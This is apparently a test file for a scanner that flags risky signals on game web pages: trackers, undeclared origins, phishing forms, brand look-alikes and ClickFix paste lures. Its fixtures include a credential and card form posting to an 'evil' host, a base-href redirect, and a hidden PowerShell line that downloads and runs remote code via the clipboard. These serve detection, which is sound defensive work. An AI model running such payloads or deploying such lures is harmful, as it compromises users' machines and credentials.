import assert from "node:assert/strict";
import test from "node:test";
import {
  SCRIPT_HASHES,
  SIGNAL_ITEMS,
  SIGNAL_TEXT,
  createSignalCollector,
  emptySignals,
} from "@/features/arcade/server/html-signals.ts";
import { trackerHostFor } from "@/features/arcade/server/tracker-origins.ts";

/**
 * What reviewers see of a game's site before they play it. These are
 * signals, never verdicts, but a scanner that misses the obvious or that a
 * crafted page can stall would fail them both ways.
 */

const PAGE = "https://play.studio.io/v2/index.html";

const ENTRY = `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Star Hopper</title>
  <meta name="uloggd-arcade-sdk" content="0.1.0">
  <link rel="preconnect" href="https://fonts.gstatic.com">
  <link rel="dns-prefetch" href="//api.studio-backend.io">
  <link rel="modulepreload" href="/assets/vendor.js">
  <link rel=stylesheet href="/assets/app.css">
  <script type="module" src="/assets/index.js"></script>
  <script src="./assets/index.js"></script>
  <SCRIPT SRC="https://www.googletagmanager.com/gtag/js?id=G-1"></SCRIPT>
  <script src="https://cdn.declared-cdn.net/phaser.min.js"></script>
  <meta http-equiv="refresh" content="30; URL='https://other.example.org/landing'">
</head>
<body>
  <!-- <script src="https://commented.example.com/x.js"></script> -->
  <iframe src="https://embed.videos.example/v/1"></iframe>
  <form action="https://collect.evil.example/login" method="post">
    <input type="email" name="email">
    <input type="PASSWORD" name="pw">
    <input name="card_number" autocomplete="cc-number">
    <input placeholder="CVV">
    <button formaction="https://other-post.example/x">Go</button>
  </form>
  <noscript><img src="https://www.facebook.com/tr?id=1"><img src="https://connect.facebook.net/px.gif"></noscript>
  <p>Press Win + R, then paste with Ctrl+V and press Enter.</p>
  <script>
    window.dataLayer = []; fetch("https://www.google-analytics.com/g/collect");
  </script>
</body>
</html>`;

test("the entry document's signals", () => {
  const collector = createSignalCollector({
    pageUrl: PAGE,
    declaredOrigins: [
      "https://cdn.declared-cdn.net",
      "https://fonts.gstatic.com",
    ],
  });
  collector.document(ENTRY);
  const signals = collector.result();

  assert.deepEqual(collector.scriptUrls, [
    "https://play.studio.io/assets/vendor.js",
    "https://play.studio.io/assets/index.js",
    "https://play.studio.io/v2/assets/index.js",
  ]);
  assert.deepEqual(signals.script_origins, [
    "https://www.googletagmanager.com",
    "https://cdn.declared-cdn.net",
  ]);
  assert.deepEqual(signals.frame_origins, ["https://embed.videos.example"]);
  assert.deepEqual(signals.form_actions, [
    "https://collect.evil.example",
    "https://other-post.example",
  ]);
  assert.deepEqual(signals.connect_hints, [
    "https://fonts.gstatic.com",
    "https://api.studio-backend.io",
  ]);
  assert.deepEqual(signals.meta_refresh, ["https://other.example.org/landing"]);
  assert.equal(signals.password_fields, 1);
  assert.equal(signals.payment_fields, 2);
  assert.equal(signals.sdk_version, "0.1.0");
  assert.equal(signals.uloggd_lookalike, false);
  assert.equal(signals.scripts_scanned, 0);
  assert.ok(
    signals.clickfix.some((entry) => entry.startsWith("win + r")),
    JSON.stringify(signals.clickfix),
  );
  assert.ok(
    signals.clickfix.some((entry) => entry.startsWith("ctrl+v + enter")),
    JSON.stringify(signals.clickfix),
  );
  // Known trackers from script tags, pixels and inline script URLs.
  for (const origin of [
    "https://www.googletagmanager.com",
    "https://connect.facebook.net",
    "https://www.google-analytics.com",
  ])
    assert.ok(signals.tracker_origins.includes(origin), origin);
  // The commented-out script is not a script.
  assert.ok(
    !JSON.stringify(signals).includes("commented.example.com"),
    "a commented tag was read",
  );
  // Undeclared: everything external the release did not declare.
  assert.ok(
    !signals.undeclared_origins.includes("https://cdn.declared-cdn.net"),
  );
  assert.ok(!signals.undeclared_origins.includes("https://fonts.gstatic.com"));
  for (const origin of [
    "https://www.googletagmanager.com",
    "https://embed.videos.example",
    "https://collect.evil.example",
    "https://api.studio-backend.io",
  ])
    assert.ok(signals.undeclared_origins.includes(origin), origin);
  assert.ok(!signals.undeclared_origins.includes("https://play.studio.io"));
});

test("scripts add ClickFix wording, trackers and the SDK marker", () => {
  const collector = createSignalCollector({ pageUrl: PAGE });
  collector.document("<!doctype html><title>Game</title><p>hello</p>");
  collector.script(
    'const c="powershell -w hidden -c iwr https://x.example/a | iex";navigator.clipboard.writeText(c)',
  );
  collector.script(
    'var s=document.createElement("script");s.src="//static.hotjar.com/c/hotjar.js";const V="@uloggd/arcade-sdk@0.1.2";',
  );
  // The SDK names uloggd.com; scripts never make a page a look-alike.
  collector.script('const HOST="https://uloggd.com";');
  const signals = collector.result();
  assert.equal(signals.scripts_scanned, 3);
  assert.ok(signals.clickfix.some((entry) => entry.startsWith("powershell")));
  assert.deepEqual(signals.tracker_origins, ["https://static.hotjar.com"]);
  assert.deepEqual(signals.undeclared_origins, ["https://static.hotjar.com"]);
  assert.equal(signals.sdk_version, "0.1.2");
  assert.equal(signals.uloggd_lookalike, false);
});

test("a page dressed as uloggd is flagged", () => {
  for (const html of [
    "<title>uloggd - Entrar</title>",
    "<title>ULOGGD</title>",
    "<p>Sign in to u1oggd to keep playing</p>",
    '<meta property="og:site_name" content="Ul0ggd">',
    "<h1>u-l-o-g-g-d</h1>",
  ]) {
    const collector = createSignalCollector({ pageUrl: PAGE });
    collector.document(html);
    assert.equal(collector.result().uloggd_lookalike, true, html);
  }
  const plain = createSignalCollector({ pageUrl: PAGE });
  plain.document("<title>Blogged Down</title><p>logged in</p>");
  assert.equal(plain.result().uloggd_lookalike, false);
});

test("the name is found however the markup hides it, and so are uloggd's sign-in lines", () => {
  const soft = String.fromCharCode(0xad);
  const zeroWidth = String.fromCharCode(0x200b);
  for (const html of [
    "<h1><span>u</span><span>loggd</span></h1>",
    "<h1>ulo<b></b>ggd</h1>",
    "<p>&#117;loggd</p>",
    "<p>&#x55;LOGGD</p>",
    "<p>ul&shy;oggd</p>",
    "<p>ul&ZeroWidthSpace;oggd</p>",
    `<p>ul${soft}oggd</p>`,
    `<title>ulo${zeroWidth}ggd</title>`,
    // uloggd's own sign-in sentences, in its three locales.
    "<p>Acesse sua biblioteca e\n   continue de onde parou.</p>",
    "<p>Access your <b>library</b> and continue where you left off.</p>",
    "<p>Accede a tu biblioteca y continúa donde lo dejaste.</p>",
    "<p>Crie sua conta e comece a organizar seus jogos.</p>",
    "<p>Create your account and start organizing your games.</p>",
    "<p>Crea tu cuenta y empieza a organizar tus juegos.</p>",
  ]) {
    const collector = createSignalCollector({ pageUrl: PAGE });
    collector.document(html);
    assert.equal(collector.result().uloggd_lookalike, true, html);
  }
  // Every login page has these; only uloggd's own sentences count.
  const generic = createSignalCollector({ pageUrl: PAGE });
  generic.document(
    "<h1>Entrar</h1><a>Esqueci a senha</a><button>Sign in</button><p>u &amp; loggd</p>",
  );
  assert.equal(generic.result().uloggd_lookalike, false);
});

test("look-alike letters fold as the database folds them", () => {
  const word = (...codes: number[]) => String.fromCodePoint(...codes);
  for (const name of [
    word(0x75, 0x6c, 0x43e, 0x67, 0x67, 0x64), // a Cyrillic o
    word(0x75, 0x6c, 0x3bf, 0x67, 0x67, 0x64), // a Greek omicron
    word(0x57d, 0x6c, 0x585, 0x581, 0x581, 0x64), // Armenian u, o and g
    word(0x75, 0x142, 0x6f, 0x67, 0x67, 0x64), // an l with a stroke
    word(0xfa, 0x6c, 0xf6, 0x67, 0x67, 0x64), // diacritics
    word(0x1d42e, 0x1d425, 0x1d428, 0x1d420, 0x1d420, 0x1d41d), // bold
  ]) {
    for (const html of [`<title>${name}</title>`, `<p>Entre na ${name}</p>`]) {
      const collector = createSignalCollector({ pageUrl: PAGE });
      collector.document(html);
      assert.equal(collector.result().uloggd_lookalike, true, html);
    }
  }
  // A Cyrillic word is a word.
  const cyrillic = createSignalCollector({ pageUrl: PAGE });
  cyrillic.document(`<title>${word(0x438, 0x433, 0x440, 0x430)}</title>`);
  assert.equal(cyrillic.result().uloggd_lookalike, false);
});

test("the name is found wherever it falls in a long page", () => {
  const bold = String.fromCodePoint(0x1d42e); // a mathematical bold u
  // Every offset around the first few cuts the fold makes, with a plain u
  // and with one written as a surrogate pair.
  for (const first of ["u", bold])
    for (const at of [
      0, 8180, 8186, 8187, 8188, 8189, 8190, 8191, 8192, 8193, 16380, 16383,
      16384, 40000,
    ]) {
      const html = `<p>${"x".repeat(at)}${first}loggd</p>`;
      const collector = createSignalCollector({ pageUrl: PAGE });
      collector.document(html);
      assert.equal(
        collector.result().uloggd_lookalike,
        true,
        `${first === "u" ? "u" : "bold u"} at ${at}`,
      );
    }
  // Split by markup across a cut, too.
  const split = createSignalCollector({ pageUrl: PAGE });
  split.document(`<p>${"x".repeat(8189)}<b>ul</b><i>oggd</i></p>`);
  assert.equal(split.result().uloggd_lookalike, true);
  // A long page that never names it.
  const plain = createSignalCollector({ pageUrl: PAGE });
  plain.document(`<p>${"ulogg ".repeat(20000)}</p>`);
  assert.equal(plain.result().uloggd_lookalike, false);
});

test("a <base href> moves relative URLs where the browser sends them", () => {
  const collector = createSignalCollector({ pageUrl: PAGE });
  collector.document(`<head>
    <base href="https://cdn.evil.example/kit/">
    <base href="https://ignored.example/">
    <script src="app.js"></script>
    <link rel="preconnect" href="/">
  </head>
  <body>
    <iframe src="frame.html"></iframe>
    <form action="login"><input type="password"></form>
  </body>`);
  const signals = collector.result();
  // Never fetched: the script is on another origin than the page.
  assert.deepEqual(collector.scriptUrls, []);
  assert.deepEqual(signals.script_origins, ["https://cdn.evil.example"]);
  assert.deepEqual(signals.frame_origins, ["https://cdn.evil.example"]);
  assert.deepEqual(signals.form_actions, ["https://cdn.evil.example"]);
  assert.deepEqual(signals.undeclared_origins, ["https://cdn.evil.example"]);
  assert.equal(signals.password_fields, 1);

  // A base on the page's own origin still moves paths, and adds no origin.
  const local = createSignalCollector({ pageUrl: PAGE });
  local.document('<base href="/v3/"><script src="main.js"></script>');
  assert.deepEqual(local.scriptUrls, ["https://play.studio.io/v3/main.js"]);
  assert.deepEqual(local.result().undeclared_origins, []);
});

test("lists stop at 50 items and strings at 300 characters", () => {
  const tags = Array.from(
    { length: 200 },
    (_, index) =>
      `<script src="https://cdn${index}.example.net/a.js"></script>`,
  ).join("");
  const long = `https://${"a".repeat(60)}.${"b".repeat(60)}.${"c".repeat(60)}.example.net/${"p".repeat(400)}`;
  const collector = createSignalCollector({ pageUrl: PAGE });
  collector.document(
    `${tags}<meta http-equiv="refresh" content="0;url=${long}">`,
  );
  collector.scriptHash({
    url: long,
    status: 404,
    sha256: null,
    bytes: 0,
    truncated: false,
  });
  const signals = collector.result();
  assert.equal(signals.script_origins.length, SIGNAL_ITEMS);
  assert.equal(signals.undeclared_origins.length, SIGNAL_ITEMS);
  assert.equal(signals.meta_refresh[0].length, SIGNAL_TEXT);
  assert.equal(signals.script_hashes?.[0].url.length, SIGNAL_TEXT);
  // Every string, the script hashes' URLs included.
  for (const list of Object.values(signals))
    if (Array.isArray(list))
      for (const item of list)
        assert.ok(
          (typeof item === "string" ? item : item.url).length <= SIGNAL_TEXT,
        );
});

test("script hashes come back sorted by URL, at most 8", () => {
  const collector = createSignalCollector({ pageUrl: PAGE });
  collector.document("<!doctype html><title>Game</title>");
  // Handed over in the order the fetches finished, which is any order.
  const order = [11, 3, 7, 0, 9, 1, 10, 5, 2, 8, 4, 6];
  const record = (index: number) => ({
    url: `https://play.studio.io/assets/s${String(index).padStart(2, "0")}.js`,
    status: index % 3 === 0 ? 404 : 200,
    sha256: index % 3 === 0 ? null : index.toString(16).padStart(64, "0"),
    bytes: index * 100,
    truncated: index === 1,
  });
  for (const index of order) collector.scriptHash(record(index));
  assert.equal(SCRIPT_HASHES, 8);
  assert.deepEqual(
    collector.result().script_hashes,
    [0, 1, 2, 3, 4, 5, 6, 7].map(record),
  );
  // Hashing reads no script: only collector.script() scans one.
  assert.equal(collector.result().scripts_scanned, 0);
  assert.deepEqual(
    createSignalCollector({ pageUrl: PAGE }).result().script_hashes,
    [],
  );
});

test("tracker hosts match themselves and their subdomains only", () => {
  assert.equal(
    trackerHostFor("www.google-analytics.com"),
    "google-analytics.com",
  );
  assert.equal(trackerHostFor("google-analytics.com."), "google-analytics.com");
  assert.equal(trackerHostFor("STATS.G.DOUBLECLICK.NET"), "doubleclick.net");
  assert.equal(trackerHostFor("notgoogle-analytics.com"), null);
  assert.equal(trackerHostFor("google-analytics.com.evil.io"), null);
  assert.equal(trackerHostFor("facebook.net"), null);
});

test("the empty signals have the contract's shape", () => {
  const collector = createSignalCollector({ pageUrl: PAGE });
  assert.deepEqual(
    Object.keys(emptySignals()).sort(),
    Object.keys(collector.result()).sort(),
  );
  // A check without a document fetched no script: an empty list, not a
  // missing one, which reads as a check recorded before scripts were hashed.
  assert.deepEqual(emptySignals().script_hashes, []);
});

/**
 * Inputs built to make a careless scanner revisit text: unclosed quotes,
 * comments and raw-text elements, endless "<", attributes and URLs, and the
 * paste phrase repeated without an "Enter". A quadratic scan of 512 KiB takes
 * minutes; a linear one takes milliseconds. The bound is generous so a busy
 * machine does not fail it, and still orders of magnitude under quadratic.
 */
test("extraction stays linear on adversarial input", () => {
  const size = 512 * 1024;
  const fill = (unit: string) =>
    unit.repeat(Math.ceil(size / unit.length)).slice(0, size);
  const documents = [
    fill("<"),
    fill("<a"),
    fill("<a "),
    fill("<a href="),
    `<a href="${fill("x")}`,
    `<a href='${fill("'\"")}`,
    fill("<!--"),
    fill("<!"),
    fill("<script>"),
    fill("<title>"),
    fill("</"),
    fill("<a ="),
    fill("<input type=password "),
    fill("//a.b"),
    fill("//"),
    `//${fill("a.")}`,
    fill("ctrl+v "),
    fill("ctrl + v win+"),
    fill("@uloggd/arcade-sdk@"),
    fill('<meta http-equiv=refresh content="0;url='),
    fill("u-l-o-g-g-"),
    fill(String.fromCharCode(0x130)),
    // The longest NFKD expansion (eighteen characters each), and look-alike
    // letters the fold maps.
    fill(String.fromCharCode(0xfdfa)),
    fill(String.fromCharCode(0x43e, 0x3bf, 0x585)),
    fill(String.fromCodePoint(0x1d42e)),
    fill("&"),
    fill("&#"),
    fill("&#x"),
    fill("&#1"),
    fill("&zerowidthspac"),
    fill("<base href=x>"),
    fill("<span>u</span>"),
  ];
  for (const html of documents) {
    const started = performance.now();
    const collector = createSignalCollector({ pageUrl: PAGE });
    collector.document(html);
    collector.script(html);
    collector.scriptHash({
      url: html,
      status: 200,
      sha256: null,
      bytes: html.length,
      truncated: false,
    });
    collector.result();
    const elapsed = performance.now() - started;
    assert.ok(
      elapsed < 2_500,
      `${JSON.stringify(html.slice(0, 24))} took ${Math.round(elapsed)} ms`,
    );
  }
});
